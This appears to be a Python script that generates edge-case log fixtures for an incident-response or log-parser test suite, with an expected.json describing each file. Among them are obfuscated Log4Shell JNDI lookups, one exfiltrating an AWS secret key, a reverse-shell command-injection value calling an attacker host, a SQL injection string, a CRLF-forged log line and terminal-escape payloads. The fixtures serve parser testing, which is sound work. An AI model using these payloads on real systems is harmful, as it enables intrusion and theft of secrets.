#!/usr/bin/env python3
# Log edge cases around the incident, in edge_case/; what each file holds and how a careful parser should treat it is in edge_case/expected.json.
# Payloads are inert strings (Log4Shell lookups point at 203.0.113.66, terminal sequences only recolour, retitle or move the cursor).
import json

from incident import ATTACKER, POD, at, combined, iso, out

edge = out / 'edge_case'
ESC, BEL = '\x1b', '\x07'
UA = 'Mozilla/5.0 (X11; Linux x86_64) Firefox/146.0'


def nginx(t, path, agent, status=200, size=612, ip=ATTACKER):
    return combined((t, ip, 'GET', path, status, size, agent))


def crlf():
    forged = nginx(at(8, 0, 30), '/', UA, ip='192.0.2.10')
    payload = forged[:-1]  # the log format's closing quote completes the forged line
    raw = nginx(at(8, 10, 50), '/', f'curl/8.11.0\r\n{payload}')
    escaped = nginx(at(8, 10, 50), '/', 'curl/8.11.0\\x0D\\x0A' + payload.replace('"', '\\x22'))
    return (raw + '\n').encode(), (escaped + '\n').encode()


def ansi():
    lines = [
        nginx(at(8, 10, 55), '/', f'{ESC}[2J{ESC}[H{ESC}[32mAll systems normal{ESC}[0m'),
        nginx(at(8, 10, 56), '/', f'{ESC}]0;admin@worker-1: ~{BEL}curl/8.11.0'),
        nginx(at(8, 10, 57), f'/{ESC}[8mhidden-path{ESC}[28m', 'curl/8.11.0'),
        nginx(at(8, 10, 58), '/admin', f'curl/8.11.0\r{ESC}[1A{ESC}[2K'),
        nginx(at(8, 10, 59), '/', f'{ESC}]8;;https://test-files.example/login{ESC}\\click{ESC}]8;;{ESC}\\'),
    ]
    return ''.join(line + '\n' for line in lines).encode()


LOG4SHELL = [
    '${jndi:ldap://203.0.113.66:1389/a}',
    '${${lower:j}${lower:n}${lower:d}${lower:i}:ldap://203.0.113.66:1389/b}',
    '${${::-j}${::-n}${::-d}${::-i}:rmi://203.0.113.66:1099/c}',
    '${jndi:${lower:l}${lower:d}a${lower:p}://203.0.113.66:1389/d}',
    '${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//203.0.113.66:1389/e}',
    '${jndi:dns://203.0.113.66/${env:AWS_SECRET_ACCESS_KEY}}',
    '${jndi:ldap://${hostName}.c2.test-files.example/f}',
    '%24%7Bjndi%3Aldap%3A%2F%2F203.0.113.66%3A1389%2Fg%7D',
    '${j${k8s:k5:-ND}i${sd:k5:-:}ldap://203.0.113.66:1389/h}',
]


def log4shell():
    lines = []
    for n, payload in enumerate(LOG4SHELL):
        in_path = payload.startswith('%24')
        lines.append(nginx(at(8, 11, 30 + n), '/?q=' + payload if in_path else '/', UA if in_path else payload))
    return ''.join(line + '\n' for line in lines).encode()


JAVA_TRACE = f'''{iso(at(8, 10, 14))} ERROR [http-nio-8080-exec-3] c.t.countryinfo.UserController - query failed for name=' OR '1'='1
org.sqlite.SQLiteException: [SQLITE_ERROR] SQL error or missing database (unrecognized token: "'1'='1'")
\tat org.sqlite.core.DB.newSQLException(DB.java:1179)
\tat org.sqlite.core.DB.throwex(DB.java:1144)
\tat com.testfiles.countryinfo.UserRepository.findByName(UserRepository.java:42)
\tat com.testfiles.countryinfo.UserController.user(UserController.java:27)
\t... 48 common frames omitted
Caused by: java.lang.IllegalStateException: statement not prepared
\tat org.sqlite.jdbc3.JDBC3Statement.execute(JDBC3Statement.java:51)
\t... 52 more
{iso(at(8, 10, 15))} INFO  [http-nio-8080-exec-4] c.t.countryinfo.UserController - GET /user 500
'''

PYTHON_TRACE = f'''{iso(at(8, 12, 7))} ERROR countryinfo.ping: ping failed
Traceback (most recent call last):
  File "/app/server.py", line 88, in ping
    output = subprocess.check_output(f"ping -c 1 {{host}}", shell=True, timeout=1)
  File "/usr/lib/python3.13/subprocess.py", line 472, in check_output
    return run(*popenargs, stdout=PIPE, timeout=timeout, check=True,
subprocess.TimeoutExpired: Command 'ping -c 1 127.0.0.1;sh -i >& /dev/tcp/{ATTACKER}/4444 0>&1' timed out after 1 seconds
{iso(at(8, 12, 8))} INFO countryinfo.ping: GET /ping 200
'''


def stack_traces():
    json_line = json.dumps({'time': iso(at(8, 10, 14)), 'level': 'ERROR', 'msg': 'query failed', 'stack_trace': JAVA_TRACE.split('\n', 1)[1].rsplit('\n', 2)[0]},
                           separators=(',', ':'))
    return JAVA_TRACE.encode(), PYTHON_TRACE.encode(), (json_line + '\n').encode()


def cri_partial():
    """CRI log lines: the kubelet splits lines over 16 KiB into P (partial) records ended by an F record; stdout and stderr interleave."""
    message = json.dumps({'time': iso(at(8, 12, 5)), 'level': 'INFO', 'msg': 'ping', 'host': f'127.0.0.1;sh -i >& /dev/tcp/{ATTACKER}/4444 0>&1',
                          'padding': 'x' * 40000}, separators=(',', ':'))
    chunks = [message[i:i + 16384] for i in range(0, len(message), 16384)]
    t = at(8, 12, 5)
    stamp = lambda ms: iso(t.replace(microsecond=ms * 1000)).replace('Z', '000000Z')  # noqa: E731
    lines = [f'{stamp(1)} stdout P {chunks[0]}', f'{stamp(2)} stderr F warning: slow ping', f'{stamp(3)} stdout P {chunks[1]}',
             f'{stamp(4)} stdout F {chunks[2]}', f'{stamp(5)} stdout F ', f'{stamp(6)} stdout F {{"msg":"after the empty line"}}']
    assert ''.join(chunks) == message and len(chunks) == 3
    return ''.join(line + '\n' for line in lines).encode(), len(message)


def time_zones():
    """The same instant 2026-12-17T08:12:05Z written in many ways, then two times that need context."""
    lines = [
        '2026-12-17T08:12:05Z shell spawned (RFC 3339 UTC)',
        '2026-12-17T09:12:05+01:00 shell spawned (RFC 3339, Europe/Oslo offset)',
        '2026-12-17T03:12:05-05:00 shell spawned (RFC 3339, US Eastern offset)',
        '2026-12-17T13:42:05+05:30 shell spawned (half-hour offset)',
        '2026-12-17 08:12:05 shell spawned (no zone; UTC only by convention)',
        '17/Dec/2026:09:12:05 +0100 shell spawned (combined log format)',
        'Dec 17 09:12:05 shell spawned (RFC 3164: no year, no zone, host local time)',
        '1797495125 shell spawned (epoch seconds)',
        '1797495125000 shell spawned (epoch milliseconds)',
        '1797495125000000000 shell spawned (epoch nanoseconds)',
        '2026-12-17T08:12:05.123456789Z shell spawned (nanosecond fraction)',
        '2026-10-25T02:30:00 Europe/Oslo ambiguous wall time (DST ends: occurs at 00:30Z and 01:30Z)',
        '2026-03-29T02:30:00 Europe/Oslo non-existent wall time (DST starts: skipped)',
        '2016-12-31T23:59:60Z leap second',
    ]
    return ''.join(line + '\n' for line in lines).encode()


def non_utf8():
    return b''.join([
        b'\xef\xbb\xbf' + f'{iso(at(8, 0))} INFO UTF-8 BOM at the start of the file\n'.encode(),
        f'{iso(at(8, 10, 1))} WARN user='.encode() + 'Bjørn Ødegård'.encode('latin-1') + b' (Latin-1, not UTF-8)\n',
        f'{iso(at(8, 10, 2))} WARN path=/data/'.encode() + b'\xc0\xaf' + b'etc/passwd (overlong UTF-8 encoding of /)\n',
        f'{iso(at(8, 10, 3))} WARN invalid bytes '.encode() + b'\xff\xfe\x80\xbf' + b' and a lone surrogate ' + b'\xed\xa0\x80' + b'\n',
        f'{iso(at(8, 10, 4))} WARN NUL inside'.encode() + b'\x00' + b'the line\n',
        f'{iso(at(8, 10, 5))} INFO valid UTF-8: '.encode() + 'Bjørn Ødegård, 東京, 🦊'.encode() + b'\n',
        f'{iso(at(8, 10, 6))} INFO cp1252 quotes: '.encode() + '“smart” – dash'.encode('cp1252') + b'\n',
        f'{iso(at(8, 10, 7))} INFO line ending CR only\r'.encode() + f'{iso(at(8, 10, 8))} INFO line ending CRLF\r\n'.encode(),
        f'{iso(at(8, 10, 9))} INFO no final newline'.encode(),
    ])


def one_megabyte():
    size = 1 << 20
    head = f'{{"time":"{iso(at(8, 12, 5))}","level":"INFO","msg":"ping","pod":"{POD}","host":"127.0.0.1;sh -i >& /dev/tcp/{ATTACKER}/4444 0>&1","pad":"'
    tail = '"}'
    line = head + 'A' * (size - len(head) - len(tail)) + tail
    assert len(line) == size
    return (f'{{"time":"{iso(at(8, 12, 4))}","level":"INFO","msg":"before"}}\n' + line + f'\n{{"time":"{iso(at(8, 12, 6))}","level":"INFO","msg":"after"}}\n').encode()


if __name__ == '__main__':
    edge.mkdir(exist_ok=True)
    raw, escaped = crlf()
    java, python, json_trace = stack_traces()
    cri, cri_size = cri_partial()
    files = {'crlf_forged_line.log': raw, 'crlf_escaped.log': escaped, 'ansi_escape.log': ansi(), 'log4shell_variants.log': log4shell(),
             'stack_trace_java.log': java, 'stack_trace_python.log': python, 'stack_trace_in_json.jsonl': json_trace, 'cri_partial.log': cri,
             'mixed_time_zones.log': time_zones(), 'non_utf8.log': non_utf8(), 'line_1mib.jsonl': one_megabyte()}
    for name, data in files.items():
        (edge / name).write_bytes(data)
    expected = {
        'crlf_forged_line.log': 'one request; its User-Agent carries a raw CRLF followed by a fake 08:00:30 line from 192.0.2.10. Physical lines: 2, records: 1',
        'crlf_escaped.log': 'the same request as an escaping logger (nginx escape=default) writes it: \\x0D\\x0A and \\x22 stay literal, 1 line',
        'ansi_escape.log': {'1': 'clear screen + green fake status', '2': 'OSC 0 window title change', '3': 'SGR 8 concealed text in the path',
                            '4': 'CR + cursor up + erase line, hides the previous line on a terminal', '5': 'OSC 8 hyperlink'},
        'log4shell_variants.log': {'lines': len(LOG4SHELL), 'payloads': LOG4SHELL, 'note': 'line 8 URL-encoded in the path, the rest in the User-Agent'},
        'stack_trace_java.log': 'records: 2 (ERROR with 9 continuation lines incl. Caused by, then INFO)',
        'stack_trace_python.log': 'records: 2 (ERROR with a 6-line traceback, then INFO)',
        'stack_trace_in_json.jsonl': 'the Java trace as one JSON string with \\n and \\t escapes',
        'cri_partial.log': {'records': 4, 'stdout record 1': f'P+P+F joined = {cri_size} bytes of JSON', 'stderr': 'interleaved F record',
                            'empty': 'F record with empty message', 'last': 'normal F record'},
        'mixed_time_zones.log': 'lines 1-11 are the same instant 2026-12-17T08:12:05Z (line 7 needs a zone and year to resolve, line 5 assumes UTC); '
                                'line 12 ambiguous, line 13 non-existent in Europe/Oslo, line 14 a leap second',
        'non_utf8.log': ['UTF-8 BOM', 'Latin-1', 'overlong / (C0 AF)', 'invalid bytes and an encoded surrogate', 'NUL', 'valid UTF-8 incl. 4-byte emoji',
                         'cp1252 quotes', 'CR-only line ending then CRLF', 'no final newline'],
        'line_1mib.jsonl': 'line 2 is exactly 1 MiB (1048576 bytes without the newline), valid JSON',
    }
    (edge / 'expected.json').write_text(json.dumps(expected, indent=1, ensure_ascii=False) + '\n')
    print({name: len(data) for name, data in files.items()})
